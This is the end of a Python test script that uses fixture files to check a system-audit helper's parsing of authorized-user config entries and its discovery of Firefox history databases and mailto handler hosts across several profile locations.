w(f"{d}/cfg/config.conf", 'AUTHORIZED_ADMINS=(JSmith "amy")  # the README\nAUTHORIZED_USERS=(2nd.shift bob)\nNEW_USERS=("carol:user")\n')
a = fa.authorized_users()
check("listed names are whole and compared without capitals", all(n in a for n in ("jsmith", "JSmith", "amy", "2nd.shift", "carol")) and not any(n in a for n in ("mith", "user", "nd.shift", "dan")), str(a))
fa.HERE = here
for i, p in enumerate((".mozilla/firefox", ".config/mozilla/firefox", "snap/firefox/common/.mozilla/firefox", ".var/app/org.mozilla.firefox/.mozilla/firefox")):
    w(f"{homes['wrenna']}/{p}/q{i}.default/places.sqlite", "")
    w(f"{homes['wrenna']}/{p}/q{i}.default/handlers.json", json.dumps({"schemes": {"mailto": {"handlers": [{"uriTemplate": f"https://mail{i}.quay.example/?u=%s"}]}}}))
check("history of every profile place", len(fa.browser_dbs(homes["wrenna"])) == 4, str(fa.browser_dbs(homes["wrenna"])))
check("link handlers of every profile place", fa.s_browser_protocol_handler("Which host opens mailto links?")[0] == [f"mail{i}.quay.example" for i in range(4)])
fa.named_homes = fa.HOME_BAK
shutil.rmtree(d, ignore_errors=True)
print("ok" if not fails else f"{fails} failed")
sys.exit(1 if fails else 0)
